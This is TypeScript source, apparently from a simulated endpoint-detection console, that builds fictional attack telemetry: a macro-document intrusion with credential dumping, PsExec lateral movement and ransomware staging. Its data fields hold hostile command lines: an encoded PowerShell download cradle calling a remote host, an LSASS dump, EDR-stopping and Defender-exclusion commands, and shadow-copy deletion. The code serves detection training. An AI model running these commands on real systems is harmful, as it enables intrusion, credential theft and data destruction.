import type {
  Endpoint,
  EndpointDeep,
  FileEvent,
  NetConn,
  ProcessEntity,
  RegistryEvent,
  SecurityEvent,
  SoftwareItem,
  Autorun,
} from "./types";
import { addMinutes, SIM_EPOCH } from "./format";
import { chance, int, pick, randomHex, randomIp, rngFor } from "./rng";

const cache = new Map<string, EndpointDeep>();

function endpointNumber(endpointId: string): string {
  return endpointId.replace("EP-", "");
}

function procId(endpointId: string, n: number): string {
  return `PRC-${endpointNumber(endpointId)}-${String(n).padStart(2, "0")}`;
}

function net(
  seed: string,
  index: number,
  timestamp: string,
  partial: Partial<NetConn> & Pick<NetConn, "dstIp" | "dstPort">,
): NetConn {
  const rng = rngFor(`${seed}-net-${index}`);
  return {
    id: `CON-${seed}-${index}`,
    timestamp,
    direction: "outbound",
    protocol: "HTTPS",
    srcIp: "10.20.4.14",
    srcPort: int(rng, 49152, 65535),
    domain: partial.domain,
    bytesIn: int(rng, 1200, 3_000_000),
    bytesOut: int(rng, 600, 900_000),
    geo: partial.geo ?? pick(rng, ["US", "NL", "DE", "IE", "SG"]),
    asn: partial.asn ?? pick(rng, ["AS15169 Google", "AS8075 Microsoft", "AS13335 Cloudflare"]),
    verdict: partial.verdict ?? "benign",
    ja3: partial.ja3,
    ...partial,
  };
}

function fileEvent(
  seed: string,
  index: number,
  timestamp: string,
  action: FileEvent["action"],
  path: string,
  verdict: FileEvent["verdict"] = "benign",
  hash?: string,
): FileEvent {
  return {
    id: `FIL-${seed}-${index}`,
    timestamp,
    action,
    path,
    verdict,
    hash,
    size: 1024 + index * 137,
    signer: verdict === "benign" ? "Microsoft Corporation" : undefined,
  };
}

function reg(
  seed: string,
  index: number,
  timestamp: string,
  action: RegistryEvent["action"],
  key: string,
  value: string,
  processId: string,
): RegistryEvent {
  return { id: `REG-${seed}-${index}`, timestamp, action, key, value, processId };
}

/* -------------------------------------------------------------------------- */
/*  Crafted process trees                                                     */
/* -------------------------------------------------------------------------- */

function craftedEP014(endpoint: Endpoint): EndpointDeep {
  const base = SIM_EPOCH;
  const processes: ProcessEntity[] = [
    {
      id: procId("EP-014", 1), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "explorer.exe", path: "C:\\Windows\\explorer.exe",
      commandLine: "C:\\Windows\\explorer.exe",
      pid: 3112, ppid: 2840, user: "Daniel Ruiz", startTime: addMinutes(base, -220),
      status: "running", hashSha256: "c5b6e8a1f3d9b7c2e4a6f8d0b2c4e6a8f0d2b4c6e8a0f2d4b6c8e0a2f4d6b8c0",
      hashMd5: "b3c1e9a7f5d3b1c9e7a5f3d1b9c7e5a3", signer: "Microsoft Windows", signed: true,
      signatureStatus: "valid", verdict: "benign", confidence: 2, prevalence: 99.8,
      firstSeen: addMinutes(base, -220), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: [], description: "Windows Explorer shell.",
      explanation: "The interactive desktop shell. Normal parent for user-launched applications.", storylineId: undefined,
      alertIds: [], network: [], fileEvents: [], registryEvents: [], modules: ["shell32.dll", "explorerframe.dll"],
      childrenIds: [procId("EP-014", 2)], malicious: false, cpu: 0.3, memoryMb: 118,
    },
    {
      id: procId("EP-014", 2), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "outlook.exe", path: "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
      commandLine: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\"",
      pid: 4410, ppid: 3112, parentId: procId("EP-014", 1), parentName: "explorer.exe",
      user: "Daniel Ruiz", startTime: addMinutes(base, -214), status: "running",
      hashSha256: "8d4f2a6c0e8b5d3f1a7c9e2b4d6f8a0c3e5b7d9f1a4c6e8b0d2f5a7c9e1b3d6f",
      hashMd5: "2a4c6e8b0d2f4a6c8e0b2d4f6a8c0e2b", signer: "Microsoft Corporation", signed: true,
      signatureStatus: "valid", verdict: "benign", confidence: 2, prevalence: 96.2,
      firstSeen: addMinutes(base, -214), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: [],
      description: "Microsoft Outlook mail client.", explanation: "The user's email client. Opened the malicious invoice attachment.", storylineId: undefined,
      alertIds: [], network: [net("EP014-OUT", 1, addMinutes(base, -214), { dstIp: "40.99.12.18", dstPort: 443, domain: "outlook.office365.com", protocol: "HTTPS", direction: "outbound" })],
      fileEvents: [], registryEvents: [], modules: ["mso.dll", "olmapi32.dll"], childrenIds: [procId("EP-014", 3)],
      malicious: false, cpu: 1.1, memoryMb: 286,
    },
    {
      id: procId("EP-014", 3), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "WINWORD.EXE", path: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
      commandLine: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\" /n \"C:\\Users\\druiz\\Downloads\\Invoice_NWL-88412.docm\"",
      pid: 6120, ppid: 4410, parentId: procId("EP-014", 2), parentName: "outlook.exe",
      user: "Daniel Ruiz", startTime: addMinutes(base, -63), status: "terminated", endTime: addMinutes(base, -58),
      hashSha256: "a7c3e9b5d1f8a4c6e2b0d7f9a3c5e1b8d4f6a0c2e8b5d7f1a9c3e6b0d4f8a2c6",
      hashMd5: "9e7c5a3f1d9b7c5e3a1f9d7b5c3e1a9f", signer: "Microsoft Corporation", signed: true,
      signatureStatus: "valid", verdict: "suspicious", confidence: 88, prevalence: 92.1,
      firstSeen: addMinutes(base, -63), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: ["T1204.002"],
      description: "Microsoft Word opened a macro-enabled invoice document from Downloads.",
      explanation: "Word itself is legitimate, but it opened an untrusted DOCM from email and spawned PowerShell. This is the initial execution point.",
      alertIds: ["ALT-1014"], network: [], fileEvents: [
        fileEvent("EP014-WORD", 1, addMinutes(base, -63), "execute", "C:\\Users\\druiz\\Downloads\\Invoice_NWL-88412.docm", "malicious", "7c9e13d4a8b5f2e16d0c3a9b7e4f1d8c2a6b5e9f3d0a7c4b1e8f2a6d9c3b5e7f"),
        fileEvent("EP014-WORD", 2, addMinutes(base, -62), "create", "C:\\Users\\druiz\\AppData\\Local\\Temp\\~WRS1A2.tmp", "suspicious"),
      ], registryEvents: [], modules: ["vbe7.dll", "mso.dll"], childrenIds: [procId("EP-014", 4)],
      malicious: true, cpu: 0, memoryMb: 0,
    },
    {
      id: procId("EP-014", 4), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "powershell.exe", path: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
      commandLine: "powershell.exe -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwAHMAOgAvAC8AYwBkAG4ALQB1AHAAZABhAHQAZQBzAHkAbgBjAC4AYwBvAG0ALwBzAHQAYQBnAGUAMgAuAGQAbABsACcAKQA=",
      decodedCommand: "IEX(New-Object Net.WebClient).DownloadString('https://cdn-updatesync.com/stage2.dll')",
      pid: 7132, ppid: 6120, parentId: procId("EP-014", 3), parentName: "WINWORD.EXE",
      user: "Daniel Ruiz", startTime: addMinutes(base, -62), status: "terminated", endTime: addMinutes(base, -57),
      hashSha256: "6f1c2e3d9a8b5f4e1d0c3a9b7e4f2d8c6a5b3e9f1d0a8c7b4e2f5a9d3c6b1e8f",
      hashMd5: "f1a3c5e7b9d1f3a5c7e9b1d3f5a7c9e1", signer: "Microsoft Windows", signed: true,
      signatureStatus: "valid", verdict: "malicious", confidence: 96, prevalence: 0.4,
      firstSeen: addMinutes(base, -62), executionCount: 1, vtScore: 18, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: ["T1059.001", "T1027.010", "T1204.002", "T1105"],
      description: "Encoded PowerShell download cradle spawned by Microsoft Word.",
      explanation: "PowerShell is signed by Microsoft, but it was launched by Word, hidden, with an encoded command that downloads a remote DLL. This combination is malicious and is the first stage of the intrusion.",
      storylineId: "Silent Ledger", alertIds: ["ALT-1001", "ALT-1014"], incidentId: "INC-2001",
      network: [net("EP014-PS", 1, addMinutes(base, -60), { dstIp: "185.234.72.19", dstPort: 443, domain: "cdn-updatesync.com", protocol: "HTTPS", direction: "outbound", verdict: "malicious", geo: "NL", asn: "AS200373 PQ Hosting", bytesOut: 188416 })],
      fileEvents: [
        fileEvent("EP014-PS", 1, addMinutes(base, -60), "create", "C:\\Users\\druiz\\AppData\\Local\\Temp\\wupdate.dll", "malicious", "9b7f2a4c8e1d6f3a0b5c9e2d7f4a1c8e3b6d9f2a5c8e1b4d7f0a3c6e9b2d5f8a"),
        fileEvent("EP014-PS", 2, addMinutes(base, -61), "write", "C:\\Users\\druiz\\AppData\\Local\\Temp\\wupdate.dll", "malicious"),
      ],
      registryEvents: [reg("EP014-PS", 1, addMinutes(base, -59), "set", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "OneDriveSync = C:\\Users\\druiz\\AppData\\Local\\Temp\\wupdate.dll", procId("EP-014", 4))],
      modules: ["System.Management.Automation.dll", "System.Net.WebClient.dll"],
      childrenIds: [procId("EP-014", 5)], malicious: true, cpu: 0, memoryMb: 0,
    },
    {
      id: procId("EP-014", 5), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "rundll32.exe", path: "C:\\Windows\\System32\\rundll32.exe",
      commandLine: "rundll32.exe C:\\Users\\druiz\\AppData\\Local\\Temp\\wupdate.dll,Start",
      pid: 7210, ppid: 7132, parentId: procId("EP-014", 4), parentName: "powershell.exe",
      user: "Daniel Ruiz", startTime: addMinutes(base, -59), status: "running",
      hashSha256: "3a5c7e9b1d4f6a8c0e2b5d7f9a1c3e6b8d0f2a4c7e9b1d5f3a8c6e0b4d2f7a9c",
      hashMd5: "4b6d8f0a2c4e6a8c0e2b4d6f8a0c2e4b", signer: "Microsoft Windows", signed: true,
      signatureStatus: "valid", verdict: "malicious", confidence: 94, prevalence: 0.2,
      firstSeen: addMinutes(base, -59), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: ["T1218.011", "T1071.001", "T1573"],
      description: "rundll32 loaded the stage-2 DLL and established a Cobalt Strike beacon.",
      explanation: "rundll32 is a signed Windows binary abused to load an unsigned payload. It is the parent of the LSASS dump and keeps a periodic HTTPS beacon to 185.234.72.19.",
      storylineId: "Silent Ledger", alertIds: ["ALT-1003", "ALT-1001", "ALT-1013"], incidentId: "INC-2001",
      network: [
        net("EP014-RLL", 1, addMinutes(base, -54), { dstIp: "185.234.72.19", dstPort: 443, domain: "cdn-updatesync.com", protocol: "HTTPS", direction: "outbound", verdict: "malicious", geo: "NL", asn: "AS200373 PQ Hosting", bytesIn: 12040, bytesOut: 1210240, ja3: "72a589da586844d7f0818ce684948eea" }),
        net("EP014-RLL", 2, addMinutes(base, -53), { dstIp: "185.234.72.19", dstPort: 443, domain: "cdn-updatesync.com", protocol: "HTTPS", direction: "outbound", verdict: "malicious", geo: "NL", asn: "AS200373 PQ Hosting", bytesIn: 9800, bytesOut: 88000, ja3: "72a589da586844d7f0818ce684948eea" }),
      ],
      fileEvents: [fileEvent("EP014-RLL", 1, addMinutes(base, -40), "create", "C:\\Windows\\Temp\\lsass.dmp", "malicious", "c1e3a5b7d9f2a4c6e8b0d3f5a7c9e1b4d6f8a0c2e5b7d9f1a3c6e8b0d2f4a6c")],
      registryEvents: [reg("EP014-RLL", 1, addMinutes(base, -52), "set", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "OneDriveSync", procId("EP-014", 5))],
      modules: ["wupdate.dll", "wininet.dll", "crypt32.dll"],
      childrenIds: [procId("EP-014", 6), procId("EP-014", 7)], malicious: true, cpu: 2.4, memoryMb: 64,
    },
    {
      id: procId("EP-014", 6), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "procdump64.exe", path: "C:\\Windows\\Temp\\procdump64.exe",
      commandLine: "procdump64.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\lsass.dmp",
      pid: 7304, ppid: 7210, parentId: procId("EP-014", 5), parentName: "rundll32.exe",
      user: "Daniel Ruiz", startTime: addMinutes(base, -39), status: "terminated", endTime: addMinutes(base, -37),
      hashSha256: "3f7a1c9e5b2d8f0a6c4e1b7d9f3a5c8e2b6d0f4a7c1e9b5d3f8a2c6e0b4d7f1a",
      hashMd5: "7f9b1d3f5a7c9e1b3d5f7a9c1e3b5d7f", signed: false,
      signatureStatus: "unsigned", verdict: "malicious", confidence: 98, prevalence: 0.1,
      firstSeen: addMinutes(base, -39), executionCount: 1, vtScore: 62, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: ["T1003.001", "T1003"],
      description: "Credential dumping via LSASS minidump.",
      explanation: "procdump64 is a legitimate Sysinternals tool, but this copy is unsigned, lives in Windows\\Temp, and was spawned by the beacon to dump LSASS memory. The dump contains reusable credential material.",
      storylineId: "Silent Ledger", alertIds: ["ALT-1002"], incidentId: "INC-2001",
      network: [], fileEvents: [
        fileEvent("EP014-PD", 1, addMinutes(base, -39), "execute", "C:\\Windows\\Temp\\procdump64.exe", "malicious", "3f7a1c9e5b2d8f0a6c4e1b7d9f3a5c8e2b6d0f4a7c1e9b5d3f8a2c6e0b4d7f1a"),
        fileEvent("EP014-PD", 2, addMinutes(base, -38), "create", "C:\\Windows\\Temp\\lsass.dmp", "malicious"),
      ],
      registryEvents: [], modules: ["dbghelp.dll", "advapi32.dll"], childrenIds: [], malicious: true, cpu: 0, memoryMb: 0,
    },
    {
      id: procId("EP-014", 7), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "cmd.exe", path: "C:\\Windows\\System32\\cmd.exe",
      commandLine: 'cmd.exe /c sc stop AegisSensor & powershell -Command "Add-MpPreference -ExclusionPath C:\\Users\\druiz\\AppData\\Local\\Temp"',
      pid: 7412, ppid: 7210, parentId: procId("EP-014", 5), parentName: "rundll32.exe",
      user: "Daniel Ruiz", startTime: addMinutes(base, -44), status: "terminated", endTime: addMinutes(base, -43),
      hashSha256: "b4d6f8a0c2e4b6d8f0a2c4e6b8d0f2a4c6e8b0d2f4a6c8e0b2d4f6a8c0e2b4d6",
      hashMd5: "d5f7a9c1e3b5d7f9a1c3e5b7d9f1a3c5", signer: "Microsoft Windows", signed: true,
      signatureStatus: "valid", verdict: "malicious", confidence: 92, prevalence: 3.2,
      firstSeen: addMinutes(base, -44), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: ["T1562.001", "T1070"],
      description: "Attempted EDR tampering and Defender exclusion.",
      explanation: "The command attempted to stop the endpoint sensor and exclude the malware directory from Defender. The sensor blocked the service stop but the exclusion was written.",
      storylineId: "Silent Ledger", alertIds: ["ALT-1013"], incidentId: "INC-2001",
      network: [], fileEvents: [], registryEvents: [
        reg("EP014-CMD", 1, addMinutes(base, -44), "set", "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths", "C:\\Users\\druiz\\AppData\\Local\\Temp", procId("EP-014", 7)),
      ],
      modules: [], childrenIds: [procId("EP-014", 8)], malicious: true, cpu: 0, memoryMb: 0,
    },
    {
      id: procId("EP-014", 8), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "psexec.exe", path: "C:\\Users\\druiz\\AppData\\Local\\Temp\\psexec.exe",
      commandLine: "psexec.exe \\\\SRV-APP-021 -accepteula -s -d cmd.exe /c whoami",
      pid: 7502, ppid: 7412, parentId: procId("EP-014", 7), parentName: "cmd.exe",
      user: "Daniel Ruiz", startTime: addMinutes(base, -31), status: "terminated", endTime: addMinutes(base, -30),
      hashSha256: "1a3c5e7b9d2f4a6c8e0b3d5f7a9c1e3b6d8f0a2c4e7b9d1f5a3c6e8b0d2f4a7c",
      hashMd5: "1c3e5a7b9d1f3a5c7e9b1d3f5a7c9e1b", signed: false,
      signatureStatus: "unsigned", verdict: "malicious", confidence: 87, prevalence: 1.1,
      firstSeen: addMinutes(base, -31), executionCount: 1, vtScore: 41, vtEngines: 72,
      integrity: "medium", architecture: "x64", techniqueIds: ["T1021.002", "T1570"],
      description: "Lateral movement to SRV-APP-021 over SMB.",
      explanation: "The beacon's shell downloaded and ran an unsigned PsExec to create a service on an application server using the harvested credentials.",
      storylineId: "Silent Ledger", alertIds: ["ALT-1016", "ALT-1002"], incidentId: "INC-2001",
      network: [net("EP014-PSX", 1, addMinutes(base, -31), { dstIp: "10.20.8.21", dstPort: 445, domain: undefined, protocol: "SMB", direction: "lateral", verdict: "malicious", geo: "Internal", asn: "NWL-LAN" })],
      fileEvents: [fileEvent("EP014-PSX", 1, addMinutes(base, -31), "create", "\\\\SRV-APP-021\\ADMIN$\\PSEXESVC.exe", "malicious")],
      registryEvents: [], modules: [], childrenIds: [], malicious: true, cpu: 0, memoryMb: 0,
    },
    {
      id: procId("EP-014", 9), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "chrome.exe", path: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
      commandLine: "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --type=renderer",
      pid: 8890, ppid: 3040, parentId: undefined, parentName: "chrome.exe",
      user: "Daniel Ruiz", startTime: addMinutes(base, -180), status: "running",
      hashSha256: "e7a1c3b5d7f9a2c4e6b8d0f2a4c6e8b0d2f4a6c8e0b2d4f6a8c0e2b4d6f8a0c2",
      hashMd5: "a1c3e5b7d9f2a4c6e8b0d2f4a6c8e0b2", signer: "Google LLC", signed: true,
      signatureStatus: "valid", verdict: "benign", confidence: 2, prevalence: 99.1,
      firstSeen: addMinutes(base, -180), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "low", architecture: "x64", techniqueIds: [], description: "Google Chrome renderer.",
      explanation: "Normal user browsing. Used to check the invoice portal later in the timeline.",
      alertIds: [], network: [net("EP014-CHR", 1, addMinutes(base, -178), { dstIp: "142.250.72.14", dstPort: 443, domain: "www.google.com", protocol: "HTTPS", direction: "outbound" })],
      fileEvents: [], registryEvents: [], modules: ["chrome.dll"], childrenIds: [], malicious: false, cpu: 1.8, memoryMb: 512,
    },
  ];

  return {
    endpointId: endpoint.id,
    processes,
    network: processes.flatMap((p) => p.network),
    events: [],
    files: processes.flatMap((p) => p.fileEvents),
    autoruns: [
      { id: "AUT-014-1", endpointId: endpoint.id, name: "OneDriveSync", path: "C:\\Users\\druiz\\AppData\\Local\\Temp\\wupdate.dll", type: "registry-run", publisher: "Unknown", enabled: true, verified: false, risk: "high", lastRun: addMinutes(base, -59) },
      { id: "AUT-014-2", endpointId: endpoint.id, name: "Microsoft OneDrive", path: "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe", type: "registry-run", publisher: "Microsoft Corporation", enabled: true, verified: true, risk: "low", lastRun: addMinutes(base, -90) },
      { id: "AUT-014-3", endpointId: endpoint.id, name: "Teams Machine-Wide Installer", path: "C:\\Program Files\\Microsoft\\Teams\\Update.exe", type: "scheduled-task", publisher: "Microsoft Corporation", enabled: true, verified: true, risk: "low", lastRun: addMinutes(base, -240) },
      { id: "AUT-014-4", endpointId: endpoint.id, name: "Aegis Sensor", path: "C:\\Program Files\\Aegis\\aegis-sensor.exe", type: "service", publisher: "Aegis Security", enabled: true, verified: true, risk: "low", lastRun: addMinutes(base, -1) },
    ],
    software: [
      { id: "SW-014-1", endpointId: endpoint.id, name: "Microsoft 365 Apps", version: "16.0.17928.20156", publisher: "Microsoft", installDate: addDaysISO(-320), vulnerable: true, cveIds: ["CVE-2024-21413", "CVE-2023-23397"] },
      { id: "SW-014-2", endpointId: endpoint.id, name: "Google Chrome", version: "129.0.6668.90", publisher: "Google", installDate: addDaysISO(-35), vulnerable: true, cveIds: ["CVE-2024-7971"] },
      { id: "SW-014-3", endpointId: endpoint.id, name: "Aegis Sensor", version: "23.4.1.152", publisher: "Aegis Security", installDate: addDaysISO(-120), vulnerable: false, cveIds: [] },
      { id: "SW-014-4", endpointId: endpoint.id, name: "Python 3.12", version: "3.12.5", publisher: "Python Software Foundation", installDate: addDaysISO(-200), vulnerable: false, cveIds: [] },
      { id: "SW-014-5", endpointId: endpoint.id, name: "7-Zip", version: "23.01", publisher: "Igor Pavlov", installDate: addDaysISO(-400), vulnerable: false, cveIds: [] },
    ],
    timeline: [],
    riskDrivers: ["Active Cobalt Strike beacon", "Credential dumping on host", "EDR tampering attempt", "Missing Office and Chrome patches"],
  };
}

function addDaysISO(days: number): string {
  return addMinutes(SIM_EPOCH, days * 1440);
}

function craftedEP021(endpoint: Endpoint): EndpointDeep {
  const t = addMinutes(SIM_EPOCH, -30);
  const processes: ProcessEntity[] = [
    {
      id: procId("EP-021", 1), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "svchost.exe", path: "C:\\Windows\\System32\\svchost.exe", commandLine: "C:\\Windows\\System32\\svchost.exe -k netsvcs",
      pid: 1240, ppid: 820, user: "NT AUTHORITY\\SYSTEM", startTime: addDaysISO(-4), status: "running",
      hashSha256: randomHex(rngFor("EP021-svc"), 32), hashMd5: randomHex(rngFor("EP021-svcmd5"), 16),
      signer: "Microsoft Windows", signed: true, signatureStatus: "valid", verdict: "benign", confidence: 1,
      prevalence: 99.9, firstSeen: addDaysISO(-4), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "system", architecture: "x64", techniqueIds: [], description: "Windows service host.",
      explanation: "Normal system process.", alertIds: [], network: [], fileEvents: [], registryEvents: [],
      modules: ["sechost.dll"], childrenIds: [], malicious: false, cpu: 0.2, memoryMb: 42,
    },
    {
      id: procId("EP-021", 2), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "PSEXESVC.exe", path: "C:\\Windows\\PSEXESVC.exe",
      commandLine: "C:\\Windows\\PSEXESVC.exe",
      pid: 4180, ppid: 820, parentId: procId("EP-021", 1), parentName: "services.exe",
      user: "NT AUTHORITY\\SYSTEM", startTime: t, status: "running",
      hashSha256: "1a3c5e7b9d2f4a6c8e0b3d5f7a9c1e3b6d8f0a2c4e7b9d1f5a3c6e8b0d2f4a7c",
      hashMd5: "1c3e5a7b9d1f3a5c7e9b1d3f5a7c9e1b", signed: false, signatureStatus: "unsigned",
      verdict: "malicious", confidence: 90, prevalence: 0.1, firstSeen: t, executionCount: 1,
      vtScore: 41, vtEngines: 72, integrity: "system", architecture: "x64",
      techniqueIds: ["T1021.002", "T1569.002"],
      description: "PsExec service created remotely from WS-FIN-014.",
      explanation: "A remote service was created using the compromised finance account. This is the lateral movement landing point and should be contained immediately.",
      alertIds: ["ALT-1016"], incidentId: "INC-2001",
      network: [net("EP021-PSX", 1, addMinutes(SIM_EPOCH, -30), { dstIp: "10.20.4.14", dstPort: 445, protocol: "SMB", direction: "inbound", verdict: "malicious", geo: "Internal", asn: "NWL-LAN" })],
      fileEvents: [fileEvent("EP021-PSX", 1, addMinutes(SIM_EPOCH, -30), "execute", "C:\\Windows\\PSEXESVC.exe", "malicious")],
      registryEvents: [reg("EP021-PSX", 1, addMinutes(SIM_EPOCH, -30), "create-key", "HKLM\\SYSTEM\\CurrentControlSet\\Services\\PSEXESVC", "ImagePath = C:\\Windows\\PSEXESVC.exe", procId("EP-021", 2))],
      modules: [], childrenIds: [procId("EP-021", 3)], malicious: true, cpu: 0.1, memoryMb: 8,
    },
    {
      id: procId("EP-021", 3), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "cmd.exe", path: "C:\\Windows\\System32\\cmd.exe", commandLine: "cmd.exe /c whoami /priv",
      pid: 4244, ppid: 4180, parentId: procId("EP-021", 2), parentName: "PSEXESVC.exe",
      user: "NT AUTHORITY\\SYSTEM", startTime: addMinutes(SIM_EPOCH, -29), status: "terminated",
      endTime: addMinutes(SIM_EPOCH, -28), hashSha256: "b4d6f8a0c2e4b6d8f0a2c4e6b8d0f2a4c6e8b0d2f4a6c8e0b2d4f6a8c0e2b4d6",
      hashMd5: "d5f7a9c1e3b5d7f9a1c3e5b7d9f1a3c5", signer: "Microsoft Windows", signed: true,
      signatureStatus: "valid", verdict: "malicious", confidence: 85, prevalence: 4.2, firstSeen: addMinutes(SIM_EPOCH, -29),
      executionCount: 1, vtScore: 0, vtEngines: 72, integrity: "system", architecture: "x64",
      techniqueIds: ["T1087", "T1082"], description: "Discovery commands run as SYSTEM.",
      explanation: "The remote service immediately enumerated privileges. This confirms interactive hands-on-keyboard activity.",
      alertIds: ["ALT-1016"], incidentId: "INC-2001", network: [], fileEvents: [], registryEvents: [],
      modules: [], childrenIds: [], malicious: true, cpu: 0, memoryMb: 0,
    },
  ];
  return { endpointId: endpoint.id, processes, network: processes.flatMap((p) => p.network), events: [], files: processes.flatMap((p) => p.fileEvents), autoruns: [], software: [], timeline: [], riskDrivers: ["Remote service creation", "SYSTEM-level remote execution"] };
}

function craftedEP031(endpoint: Endpoint): EndpointDeep {
  const t = SIM_EPOCH;
  const processes: ProcessEntity[] = [
    {
      id: procId("EP-031", 1), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "sqlservr.exe", path: "C:\\Program Files\\Microsoft SQL Server\\MSSQL16.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe",
      commandLine: "\"C:\\Program Files\\Microsoft SQL Server\\MSSQL16.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe\" -s MSSQLSERVER",
      pid: 2050, ppid: 820, user: "NT SERVICE\\MSSQLSERVER", startTime: addDaysISO(-12), status: "running",
      hashSha256: randomHex(rngFor("EP031-sql"), 32), hashMd5: randomHex(rngFor("EP031-sqlmd5"), 16),
      signer: "Microsoft Corporation", signed: true, signatureStatus: "valid", verdict: "benign", confidence: 1,
      prevalence: 88, firstSeen: addDaysISO(-12), executionCount: 1, vtScore: 0, vtEngines: 72,
      integrity: "system", architecture: "x64", techniqueIds: [], description: "SQL Server database engine.",
      explanation: "Business database service. Not involved in the encryption.", alertIds: [], network: [], fileEvents: [], registryEvents: [],
      modules: ["sqlservr.exe"], childrenIds: [], malicious: false, cpu: 4.2, memoryMb: 1840,
    },
    {
      id: procId("EP-031", 2), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "cmd.exe", path: "C:\\Windows\\System32\\cmd.exe", commandLine: "cmd.exe /c vssadmin delete shadows /all /quiet",
      pid: 5120, ppid: 4880, parentId: undefined, parentName: "nwlocker.exe",
      user: "NT AUTHORITY\\SYSTEM", startTime: addMinutes(t, -24), status: "terminated", endTime: addMinutes(t, -23),
      hashSha256: "b4d6f8a0c2e4b6d8f0a2c4e6b8d0f2a4c6e8b0d2f4a6c8e0b2d4f6a8c0e2b4d6",
      hashMd5: "d5f7a9c1e3b5d7f9a1c3e5b7d9f1a3c5", signer: "Microsoft Windows", signed: true,
      signatureStatus: "valid", verdict: "malicious", confidence: 95, prevalence: 2.1, firstSeen: addMinutes(t, -24),
      executionCount: 1, vtScore: 0, vtEngines: 72, integrity: "system", architecture: "x64",
      techniqueIds: ["T1490"], description: "Shadow copy deletion command.",
      explanation: "Executed by the ransomware binary to prevent recovery. This is a high-fidelity ransomware precursor.",
      alertIds: ["ALT-1004"], incidentId: "INC-2002", network: [], fileEvents: [], registryEvents: [],
      modules: [], childrenIds: [procId("EP-031", 3)], malicious: true, cpu: 0, memoryMb: 0,
    },
    {
      id: procId("EP-031", 3), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "vssadmin.exe", path: "C:\\Windows\\System32\\vssadmin.exe", commandLine: "vssadmin.exe delete shadows /all /quiet",
      pid: 5144, ppid: 5120, parentId: procId("EP-031", 2), parentName: "cmd.exe",
      user: "NT AUTHORITY\\SYSTEM", startTime: addMinutes(t, -24), status: "terminated", endTime: addMinutes(t, -23),
      hashSha256: "c7e9b1d3f5a7c9e1b4d6f8a0c2e5b7d9f1a3c6e8b0d2f4a6c8e0b2d4f6a8c0e2",
      hashMd5: "e9b1d3f5a7c9e1b4d6f8a0c2e5b7d9f1", signer: "Microsoft Windows", signed: true,
      signatureStatus: "valid", verdict: "malicious", confidence: 99, prevalence: 0.8, firstSeen: addMinutes(t, -24),
      executionCount: 1, vtScore: 0, vtEngines: 72, integrity: "system", architecture: "x64",
      techniqueIds: ["T1490"], description: "vssadmin deleted all volume shadow copies.",
      explanation: "The binary is signed, but the action is destructive and was initiated by an unsigned binary in ProgramData. This is ransomware staging, not administration.",
      alertIds: ["ALT-1004"], incidentId: "INC-2002", network: [], fileEvents: [], registryEvents: [],
      modules: ["vssapi.dll"], childrenIds: [], malicious: true, cpu: 0, memoryMb: 0,
    },
    {
      id: procId("EP-031", 4), endpointId: endpoint.id, endpointHostname: endpoint.hostname,
      name: "nwlocker.exe", path: "C:\\ProgramData\\nwlocker.exe",
      commandLine: "C:\\ProgramData\\nwlocker.exe --threads 16 --paths D:\\Shares",
      pid: 4880, ppid: 4044, user: "NT AUTHORITY\\SYSTEM", startTime: addMinutes(t, -26), status: "running",
      hashSha256: "2e9a7c1b5d3f8a0c6e4b2d7f9a1c5e8b3d6f0a4c7e2b9d5f1a8c3e6b0d4f7a2c",
      hashMd5: "4c6e8a0c2e4b6d8f0a2c4e6b8d0f2a4c", signed: false, signatureStatus: "unsigned",
      verdict: "malicious", confidence: 99, prevalence: 0.05, firstSeen: addMinutes(t, -26), executionCount: 1,
      vtScore: 58, vtEngines: 70, integrity: "system", architecture: "x64",
      techniqueIds: ["T1486", "T1490", "T1489"], description: "Ransomware encryptor writing .nwlocked files.",
